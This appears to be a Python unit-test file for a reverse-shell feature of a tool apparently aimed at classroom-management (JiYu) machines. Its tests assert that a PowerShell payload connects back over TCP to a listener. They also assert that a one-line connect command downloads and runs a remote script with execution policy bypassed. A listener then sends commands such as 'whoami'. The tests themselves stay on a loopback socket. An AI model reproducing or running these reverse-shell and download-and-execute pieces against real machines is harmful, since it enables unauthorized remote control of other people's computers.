# SPDX-License-Identifier: MIT
"""反弹终端的离线测试：脚本正文、连接命令与本机回环会话。"""

import socket
import threading
import time
import unittest
from contextlib import suppress

from NeoJiYuTrainer.Features.Shell import Service as shell


class PayloadTests(unittest.TestCase):
    """目标端脚本只依赖 ASCII，避免下载时被系统代码页破坏。"""

    def test_script_uses_utf8_channel(self):
        text = shell.payload_script("10.0.0.5", 4705)
        self.assertIn("New-Object Net.Sockets.TCPClient('10.0.0.5',4705)", text)
        self.assertIn("System.Text.UTF8Encoding($false)", text)
        self.assertNotIn("ASCIIEncoding", text)

    def test_script_is_ascii_only(self):
        text = shell.payload_script("10.0.0.5", 4705)
        text.encode("ascii")

    def test_script_splits_lines(self):
        text = shell.payload_script("10.0.0.5", 4705)
        self.assertIn("$buf.IndexOf([char]10)", text)
        self.assertIn("TrimEnd([char]13)", text)
        self.assertIn("'[!] '+$_.Exception.Message", text)
        self.assertIn("Out-String -Width 4096", text)

    def test_script_sends_prompt_before_reading(self):
        text = shell.payload_script("10.0.0.5", 4705)
        write = text.index("$s.Write($p,0,$p.Length)")
        read = text.index("$i=$s.Read($b,0,")
        self.assertLess(write, read)


class ConnectCommandTests(unittest.TestCase):
    def test_command_downloads_script(self):
        text = shell.connect_command("10.0.0.5", 51234)
        self.assertIn("http://10.0.0.5:51234/s.ps1", text)
        self.assertIn("Bypass", text)
        self.assertIn("$c.Proxy=$null", text)
        self.assertIn("DownloadString", text)

    def test_command_fits_remote_channel(self):
        text = shell.connect_command("10.49.151.29", 65535)
        self.assertLessEqual(len(text), shell.MAX_COMMAND_CHARS)


class ServerTests(unittest.TestCase):
    """用本机回环套接字代替真实目标，验证连回、下发与断开。"""

    def setUp(self):
        self.server = shell.ShellServer(port=0, local_ip="127.0.0.1")
        self.server.start()
        self.addCleanup(self.server.close)
        self.clients = []
        self.addCleanup(self._close_clients)

    def _close_clients(self):
        for client in self.clients:
            with suppress(OSError):
                client.close()

    def _connect(self):
        client = socket.create_connection(("127.0.0.1", self.server.port), timeout=5)
        self.clients.append(client)
        deadline = time.time() + 5
        while time.time() < deadline and not self.server.connected:
            time.sleep(0.01)
        self.assertTrue(self.server.connected)
        return client

    def test_connect_and_send(self):
        client = self._connect()
        self.assertIn("目标已连回", self.server.poll())
        self.assertTrue(self.server.send("whoami"))
        self.assertEqual(client.recv(64), b"whoami\r\n")

    def test_waiting_prompt_does_not_mark_connected(self):
        self.assertFalse(self.server.connected)
        self.assertIn("等待目标连回", self.server.poll())
        self.assertFalse(self.server.connected)
        self.assertEqual(self.server.poll(), "")

    def test_send_without_target(self):
        self.assertFalse(self.server.send("whoami"))

    def test_disconnect_is_reported(self):
        client = self._connect()
        self.server.poll()
        client.close()
        deadline = time.time() + 5
        seen = ""
        while time.time() < deadline:
            seen += self.server.poll()
            if "连接已断开" in seen:
                break
            time.sleep(0.01)
        self.assertIn("连接已断开", seen)
        self.assertFalse(self.server.connected)

    def test_new_connection_replaces_old(self):
        first = self._connect()
        old = self.server.address
        self.server.poll()
        second = self._connect()
        deadline = time.time() + 5
        while time.time() < deadline and self.server.address == old:
            time.sleep(0.01)
        self.assertNotEqual(self.server.address, old)
        self.server.poll()
        self.assertTrue(self.server.send("echo hi"))
        self.assertEqual(second.recv(64), b"echo hi\r\n")
        first.settimeout(5)
        self.assertEqual(first.recv(64), b"")

    def test_callback_host_prefers_explicit_address(self):
        self.assertEqual(self.server.callback_host("10.1.1.1"), "127.0.0.1")


class StreamDecoderTests(unittest.TestCase):
    """分块解码：块尾截断的多字节字符要留到下一块，不能整块换编码。"""

    def test_native_output_uses_stream_decoder(self):
        class _NativeShell:
            def __init__(self):
                # “中文”的 GBK 编码，分两块返回模拟 TCP 分片。
                self.chunks = [b"\xd6\xd0", b"\xce\xc4"]

            def poll(self):
                return self.chunks.pop(0) if self.chunks else b""

            @staticmethod
            def connected():
                return True

            @staticmethod
            def address():
                return "10.1.1.1"

        server = shell.ShellServer.__new__(shell.ShellServer)
        server._native_shell = _NativeShell()
        server._lock = threading.Lock()
        server._output = []
        server._native_prev_connected = True
        server._native_prev_address = "10.1.1.1"
        server._native_decoder = shell._StreamDecoder()
        self.assertEqual(server.poll() + server.poll(), "中文")

    def test_native_poll_drains_queued_status_text_once(self):
        class _IdleNativeShell:
            @staticmethod
            def poll():
                return b""

            @staticmethod
            def connected():
                return False

            @staticmethod
            def address():
                return ""

        server = shell.ShellServer.__new__(shell.ShellServer)
        server._native_shell = _IdleNativeShell()
        server._lock = threading.Lock()
        server._output = [
            "正在 0.0.0.0:1 等待目标连回…",
            "\n发送失败：目标连接已断开\n",
        ]
        server._native_prev_connected = False
        server._native_prev_address = ""
        server._native_decoder = shell._StreamDecoder()
        drained = server.poll()
        self.assertIn("等待目标连回", drained)
        self.assertIn("发送失败", drained)
        self.assertEqual(server.poll(), "")

    def test_utf8_character_split_across_chunks(self):
        decoder = shell._StreamDecoder()
        data = "你好".encode("utf-8")
        self.assertEqual(decoder.feed(data[:1]), "")
        self.assertEqual(decoder.feed(data[1:]), "你好")

    def test_gbk_character_split_across_chunks(self):
        decoder = shell._StreamDecoder()
        data = "你好".encode("gbk")
        first = decoder.feed(data[:1])
        second = decoder.feed(data[1:])
        self.assertEqual(first + second, "你好")


if __name__ == "__main__":
    unittest.main()
